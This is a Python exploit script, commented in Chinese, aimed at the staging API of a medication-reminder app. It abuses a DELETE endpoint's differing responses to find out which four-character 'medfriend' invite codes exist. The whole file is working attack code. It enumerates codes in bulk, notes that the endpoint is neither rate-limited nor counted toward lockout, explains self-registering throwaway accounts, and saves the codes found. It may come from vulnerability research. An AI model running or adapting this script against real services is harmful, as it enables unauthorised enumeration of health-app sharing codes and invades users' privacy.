#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
medfriend_invite_delete_oracle.py
Medisafe stgsync /api/v3 medfriend 邀请码 4 位（A-Z0-9）存在性 oracle

漏洞形态（三态）：
  DELETE /api/v3/user/<SELF_ID>/medfriend/invite/<CODE>/delete
    400 body "No invite found"  -> 码不存在
    403 body 空                 -> 码存在，但归属他人（无副作用，不删除）
    200 body 空                 -> 码存在且属于自己（有副作用：真删除！）

要点：
  * 需要任意一个已注册账号（staging 允许匿名 POST /api/v3/user 自注册，签发 RS256 accessToken）。
  * 需要 Authorization: Bearer <accessToken> + Installation-Id
    + Medisafe-Main-User-Id / Medisafe-Current-User-Id（都填自己的 userId）。
  * 该接口不参与 connect 侧的失败计数（connect 5 次失败 -> "Locked User"），
    因此可在账号被 connect 锁定后继续跑。
  * 实测无限速（400 发 / 156.6s / 2.6 req/s，无 429）。

用法：
  python medfriend_invite_delete_oracle.py --self-id 12880738 --token <JWT> --count 400
  python medfriend_invite_delete_oracle.py --self-id 12880738 --token <JWT> --codes-file codes.txt
  python medfriend_invite_delete_oracle.py --self-id 12880738 --token <JWT> --code ZZZ0   # 单发定标

纪律：只做存在性判定。不要对同一个"自己创建的有效码"反复打（200 会真删）；
      批量枚举请用一次性账号，避免把业务数据打坏。
"""

import argparse
import random
import string
import sys
import time

import requests

BASE = "https://stgsync.medisafeproject.com"
INSTALL_ID = "11111111-2222-4333-8444-555555555555"  # 任意 UUID v4 形态即可
ALPHABET = string.ascii_uppercase + string.digits       # 36^4 = 1,679,616

S = requests.Session()
S.trust_env = False  # 本机 fake-IP / TUN / 全局代理时必需


def make_headers(token, self_id):
    return {
        "Authorization": "Bearer " + token,
        "Installation-Id": INSTALL_ID,
        "Medisafe-Main-User-Id": str(self_id),
        "Medisafe-Current-User-Id": str(self_id),
        "Accept": "*/*",
    }


def probe(sess, base, self_id, token, code):
    """返回 ('absent'|'exists_other'|'exists_self'|'locked'|'rate_limited'|'other:...', response)"""
    url = "%s/api/v3/user/%s/medfriend/invite/%s/delete" % (base, self_id, code)
    try:
        r = sess.delete(url, headers=make_headers(token, self_id), timeout=20)
    except Exception as e:
        return "error:%s" % type(e).__name__, None
    body = (r.text or "").strip()
    if r.status_code == 400 and "No invite found" in body:
        return "absent", r
    if r.status_code == 403:
        return "exists_other", r          # 码存在且非本人：阳性信号，无副作用
    if r.status_code == 200:
        return "exists_self", r           # 码存在且本人：已被删除（注意副作用）
    if "Locked User" in body:
        return "locked", r
    if r.status_code == 429:
        return "rate_limited", r
    return "other:%s:%s" % (r.status_code, body[:80]), r


def rand_code(n=4):
    return "".join(random.choice(ALPHABET) for _ in range(n))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=BASE)
    ap.add_argument("--self-id", required=True)
    ap.add_argument("--token", required=True)
    ap.add_argument("--code", help="单发：只探一个码")
    ap.add_argument("--codes-file", help="逐行码表")
    ap.add_argument("--count", type=int, default=100, help="随机码数量（默认 100）")
    ap.add_argument("--len", type=int, default=4, help="邀请码长度（默认 4）")
    ap.add_argument("--delay", type=float, default=0.35, help="每次间隔秒（默认 0.35 ≈ 2.8 rps）")
    ap.add_argument("--out", default="invite_oracle_hits.txt")
    args = ap.parse_args()

    if args.code:
        verdict, r = probe(S, args.base, args.self_id, args.token, args.code)
        print("%s -> %s (HTTP %s, len=%s)" % (
            args.code, verdict,
            r.status_code if r is not None else "-",
            len(r.content) if r is not None else "-"))
        return

    if args.codes_file:
        with open(args.codes_file) as f:
            codes = [l.strip() for l in f if l.strip()]
    else:
        codes = [rand_code(args.len) for _ in range(args.count)]

    # 先做一发阴性基线（随机码大概率 absent），确认通道 + token 正常
    base_code = rand_code(args.len)
    v, _ = probe(S, args.base, args.self_id, args.token, base_code)
    print("[baseline] %s -> %s" % (base_code, v))
    if v.startswith("other:401") or v.startswith("error:"):
        print("[!] 通道/凭据异常（401=token 过期需重新自注册；error=代理/DNS 问题），先修再跑",
              file=sys.stderr)
        return

    stats = {}
    hits = []
    t0 = time.time()
    for i, code in enumerate(codes, 1):
        v, r = probe(S, args.base, args.self_id, args.token, code)
        stats[v] = stats.get(v, 0) + 1
        if v == "exists_other":
            hits.append(code)
            print("[+] %s exists (other owner)" % code)
        if v == "rate_limited":
            print("[!] 429 at #%d, back off 60s" % i)
            time.sleep(60)
        if args.delay:
            time.sleep(args.delay)
        if i % 50 == 0:
            el = time.time() - t0
            print("... %d/%d  %.1fs  %.2f req/s  %s" % (i, len(codes), el, i / el, stats))

    el = time.time() - t0
    print("\n== summary ==")
    for k, v in sorted(stats.items(), key=lambda x: -x[1]):
        print("  %-22s %d" % (k, v))
    print("  elapsed %.1fs, %.2f req/s" % (el, len(codes) / max(el, 1e-9)))
    if hits:
        print("  existence density: %.2f%% (%d/%d) -> extrapolated %.0f codes in 36^%d" % (
            100.0 * len(hits) / len(codes), len(hits), len(codes),
            36 ** args.len * len(hits) / len(codes), args.len))
        with open(args.out, "w") as f:
            f.write("\n".join(hits) + "\n")
        print("  hits written to %s" % args.out)


if __name__ == "__main__":
    main()